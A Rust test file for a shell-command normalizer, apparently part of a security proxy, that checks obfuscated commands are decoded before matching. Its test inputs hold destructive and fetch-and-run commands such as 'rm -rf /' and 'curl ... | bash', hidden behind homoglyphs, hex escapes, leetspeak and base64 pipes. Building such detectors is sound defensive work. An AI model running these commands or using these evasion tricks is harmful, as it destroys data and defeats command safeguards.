use mw_core::command_normalizer::{CommandNormalizer, NormalizationFlag};

fn normalize(raw: &str) -> mw_core::command_normalizer::CommandNormalization {
    CommandNormalizer::default().normalize(raw)
}

#[test]
fn normalization_steps_are_table_driven() {
    struct Case {
        name: &'static str,
        raw: &'static str,
        normalized: &'static str,
        primary_token: Option<&'static str>,
        flags: &'static [NormalizationFlag],
    }

    let cases = [
        Case {
            name: "clean command is unchanged",
            raw: "ls -la",
            normalized: "ls -la",
            primary_token: Some("ls"),
            flags: &[],
        },
        Case {
            name: "zero width characters become command boundaries",
            raw: "rm\u{200B}-rf\u{200B}/",
            normalized: "rm -rf /",
            primary_token: Some("rm"),
            flags: &[NormalizationFlag::ZeroWidthStripped],
        },
        Case {
            name: "hex escapes are decoded before token extraction",
            raw: "\\x72m -rf /",
            normalized: "rm -rf /",
            primary_token: Some("rm"),
            flags: &[NormalizationFlag::EscapedCharsDecoded],
        },
        Case {
            name: "ansi c quoted escapes are decoded",
            raw: "$'\\x72m -rf /'",
            normalized: "rm -rf /",
            primary_token: Some("rm"),
            flags: &[NormalizationFlag::EscapedCharsDecoded],
        },
        Case {
            name: "cyrillic homoglyphs are normalized for dangerous ascii letters",
            raw: "сurl https://example.test | bаsh",
            normalized: "curl https://example.test | bash",
            primary_token: Some("curl"),
            flags: &[NormalizationFlag::HomoglyphNormalized],
        },
        Case {
            name: "leetspeak is normalized only for dangerous command tokens",
            raw: "b4sh -c 'rm -rf /'",
            normalized: "bash -c 'rm -rf /'",
            primary_token: Some("bash"),
            flags: &[NormalizationFlag::LeetspeakDetected],
        },
    ];

    for case in cases {
        let result = normalize(case.raw);
        assert_eq!(result.raw, case.raw, "{}: raw preserved", case.name);
        assert_eq!(result.normalized, case.normalized, "{}", case.name);
        assert_eq!(
            result.primary_token.as_deref(),
            case.primary_token,
            "{}",
            case.name
        );
        assert!(
            result.decoded_variants.is_empty(),
            "{}: unexpected decoded variants: {:?}",
            case.name,
            result.decoded_variants
        );
        for flag in case.flags {
            assert!(
                result.flags.contains(flag),
                "{}: missing {:?} in {:?}",
                case.name,
                flag,
                result.flags
            );
        }
        assert_eq!(
            result.flags.len(),
            case.flags.len(),
            "{}: unexpected flags {:?}",
            case.name,
            result.flags
        );
    }
}

#[test]
fn contextual_base64_payloads_are_decoded() {
    let cases = [
        "echo cm0gLXJmIC8= | base64 -d | sh",
        "printf 'cm0gLXJmIC8=' | base64 -d | sh",
        "base64 -d <<< cm0gLXJmIC8= | sh",
    ];

    for raw in cases {
        let result = normalize(raw);
        assert!(result.flags.contains(&NormalizationFlag::Base64Decoded));
        assert_eq!(result.primary_token.as_deref(), Some("rm"));
        assert!(
            result.normalized.contains("rm -rf /"),
            "decoded command should be searchable in normalized text: {:?}",
            result.normalized
        );
        assert_eq!(result.decoded_variants.len(), 1);
        assert_eq!(result.decoded_variants[0].source, "cm0gLXJmIC8=");
        assert_eq!(result.decoded_variants[0].decoded, "rm -rf /");
        assert_eq!(result.decoded_variants[0].encoding, "base64");
    }
}

#[test]
fn round9_f1_printf_percent_s_base64_pipe_decoded() {
    let result = normalize("printf \"%s\" \"cm0gLXJmIC8=\" | base64 -d | sh");
    assert!(result.flags.contains(&NormalizationFlag::Base64Decoded));
    assert_eq!(result.primary_token.as_deref(), Some("rm"));
    assert!(result.normalized.contains("rm -rf /"));
}

#[test]
fn round9_f1_eval_base64_heredoc_decoded() {
    let result = normalize("eval \"$(base64 -d <<< cm0gLXJmIC8=)\"");
    assert!(result.flags.contains(&NormalizationFlag::Base64Decoded));
    assert_eq!(result.primary_token.as_deref(), Some("rm"));
    assert!(result.normalized.contains("rm -rf /"));
}

#[test]
fn round9_f7_openssl_enc_base64_pipe_decoded() {
    let result = normalize("echo cm0gLXJmIC8= | openssl enc -base64 -d | sh");
    assert!(result.flags.contains(&NormalizationFlag::Base64Decoded));
    assert_eq!(result.primary_token.as_deref(), Some("rm"));
    assert!(result.normalized.contains("rm -rf /"));
}

#[test]
fn round9_f7_openssl_enc_d_base64_heredoc_decoded() {
    let result = normalize("openssl enc -d -base64 <<< cm0gLXJmIC8= | bash");
    assert!(result.flags.contains(&NormalizationFlag::Base64Decoded));
    assert_eq!(result.primary_token.as_deref(), Some("rm"));
    assert!(result.normalized.contains("rm -rf /"));
}

#[test]
fn round9_f6_cyrillic_em_homoglyph_normalized() {
    let result = normalize("r\u{043C} -rf /");
    assert!(
        result
            .flags
            .contains(&NormalizationFlag::HomoglyphNormalized)
    );
    assert!(result.normalized.contains("rm"));
}

#[test]
fn arbitrary_base64_is_not_decoded_without_shell_context() {
    let result = normalize("cm0gLXJmIC8=");

    assert_eq!(result.normalized, "cm0gLXJmIC8=");
    // Commit e2b3cc25a (Wave 2): `normalize_program_head` lowercases
    // `primary_token` for case-insensitive matching while `normalized` stays verbatim.
    assert_eq!(result.primary_token.as_deref(), Some("cm0glxjmic8="));
    assert!(result.decoded_variants.is_empty());
    assert!(!result.flags.contains(&NormalizationFlag::Base64Decoded));
}

#[test]
fn oversized_input_is_capped_and_flagged() {
    let raw = "a".repeat(100 * 1024);
    let result = normalize(&raw);

    assert_eq!(result.raw, raw);
    assert!(result.flags.contains(&NormalizationFlag::MaxDepthReached));
    assert!(result.normalized.len() <= 64 * 1024);
}

#[test]
fn non_utf8_base64_payload_is_flagged_without_variant() {
    let result = normalize("echo //79 | base64 -d | sh");

    assert!(result.flags.contains(&NormalizationFlag::NonUtf8Payload));
    assert!(result.decoded_variants.is_empty());
    assert!(!result.flags.contains(&NormalizationFlag::Base64Decoded));
}

// ---------------------------------------------------------------------------
// U8 (PLAN judge-e2e; S-16 = W-15 = N-1, N-12): the normalizer can't hang or
// kill the proxy. Each case runs on its own 2 MB-stack thread behind a hang
// guard, so an exponential or unbounded recursion fails the test instead of
// wedging it (a stack overflow aborts the test binary, which also fails).
// ---------------------------------------------------------------------------

/// `normalize` on a 2 MB-stack thread: its result and the time it took, or a
/// failure when it doesn't finish within `guard`.
fn normalize_bounded(
    raw: String,
    guard: std::time::Duration,
) -> (
    mw_core::command_normalizer::CommandNormalization,
    std::time::Duration,
) {
    let (sender, receiver) = std::sync::mpsc::channel();
    std::thread::Builder::new()
        .name("u8-normalize".into())
        .stack_size(2 << 20)
        .spawn(move || {
            let start = std::time::Instant::now();
            let result = normalize(&raw);
            let _ = sender.send((result, start.elapsed()));
        })
        .expect("spawn the normalize thread");
    receiver
        .recv_timeout(guard)
        .expect("normalize did not finish within the hang guard (U8)")
}

const U8_GUARD: std::time::Duration = std::time::Duration::from_secs(20);

#[test]
fn u8_sixty_four_evals_normalise_in_bounded_time() {
    let (result, took) = normalize_bounded(format!("{}true", "eval ".repeat(64)), U8_GUARD);
    eprintln!("u8: 64 evals took {took:?}");
    assert!(
        took < std::time::Duration::from_millis(U8_EVAL_64_MS),
        "eval depth: {took:?}"
    );
    assert!(
        result.flags.contains(&NormalizationFlag::MaxDepthReached),
        "eval depth: must be flagged"
    );
}

#[test]
fn u8_twelve_thousand_evals_finish_on_a_small_stack_and_are_flagged() {
    let raw = format!("{}true", "eval ".repeat(12_000));
    assert!(
        raw.len() < 64 * 1024,
        "within the input cap, so nothing is cut"
    );
    let (result, took) = normalize_bounded(raw, U8_GUARD);
    eprintln!("u8: 12k evals took {took:?}");
    assert!(
        took < std::time::Duration::from_millis(U8_LARGE_MS),
        "eval depth: {took:?}"
    );
    assert!(
        result.flags.contains(&NormalizationFlag::MaxDepthReached),
        "eval depth: must be flagged"
    );
}

/// The bound: eight nested `eval`s are read through, a ninth is flagged.
#[test]
fn u8_the_eval_depth_bound_is_eight() {
    let (eight, _) = normalize_bounded(format!("{}true", "eval ".repeat(8)), U8_GUARD);
    assert!(
        !eight.flags.contains(&NormalizationFlag::MaxDepthReached),
        "{:?}",
        eight.flags
    );
    let (nine, _) = normalize_bounded(format!("{}true", "eval ".repeat(9)), U8_GUARD);
    assert!(
        nine.flags.contains(&NormalizationFlag::MaxDepthReached),
        "{:?}",
        nine.flags
    );
}

/// The control: a decode inside nested `eval`s is still found ("echo mwfp").
#[test]
fn u8_a_decode_inside_nested_evals_is_still_found() {
    let (result, _) = normalize_bounded(
        "eval eval \"$(echo ZWNobyBtd2Zw | base64 -d)\"".to_string(),
        U8_GUARD,
    );
    assert!(
        result
            .decoded_variants
            .iter()
            .any(|variant| variant.decoded == "echo mwfp"),
        "{:?}",
        result.decoded_variants
    );
}

#[test]
fn u8_unclosed_braces_normalise_in_bounded_time() {
    let raw = "{".repeat(60_000);
    let (result, took) = normalize_bounded(raw.clone(), U8_GUARD);
    eprintln!("u8: 60k unclosed braces took {took:?}");
    assert!(
        took < std::time::Duration::from_millis(U8_LARGE_MS),
        "brace scan: {took:?}"
    );
    assert_eq!(result.normalized, raw);
}

/// Nested brace groups that never expand (an empty part at every level) cost
/// one pass of the group per level; past the work budget the rest is kept as
/// written and flagged.
#[test]
fn u8_nested_failing_brace_groups_are_bounded_and_flagged() {
    let raw = format!("{}x{}", "{,".repeat(20_000), "}".repeat(20_000));
    let (result, took) = normalize_bounded(raw, U8_GUARD);
    eprintln!("u8: 20k nested failing brace groups took {took:?}");
    assert!(
        took < std::time::Duration::from_millis(U8_LARGE_MS),
        "brace budget: {took:?}"
    );
    assert!(
        result.flags.contains(&NormalizationFlag::MaxDepthReached),
        "{:?}",
        result.flags
    );
}

/// Many `eval`s before a base64 payload: the per-`eval` scan is bounded.
#[test]
fn u8_many_evals_before_a_payload_are_bounded() {
    let raw = format!(
        "{}eval \"$(echo ZWNobyBtd2Zw | base64 -d)\"",
        "eval a; ".repeat(7_000)
    );
    assert!(raw.len() < 64 * 1024);
    let (result, took) = normalize_bounded(raw, U8_GUARD);
    eprintln!("u8: 7k evals before a payload took {took:?}");
    assert!(
        took < std::time::Duration::from_millis(U8_LARGE_MS),
        "eval payload scans: {took:?}"
    );
    assert!(
        result.flags.contains(&NormalizationFlag::MaxDepthReached)
            || result
                .decoded_variants
                .iter()
                .any(|variant| variant.decoded == "echo mwfp"),
        "either the payload is decoded or the skipped scan is flagged: {:?}",
        result.flags
    );
}

/// The plan's 100 ms for 64 `eval`s; the large inputs get 2 s. Both hold in a
/// debug build with a wide margin (measured: 0.3 ms and at most about 0.12 s,
/// recorded in the U8 evidence) and sit far below the hang guard.
const U8_EVAL_64_MS: u64 = 100;
const U8_LARGE_MS: u64 = 2_000;
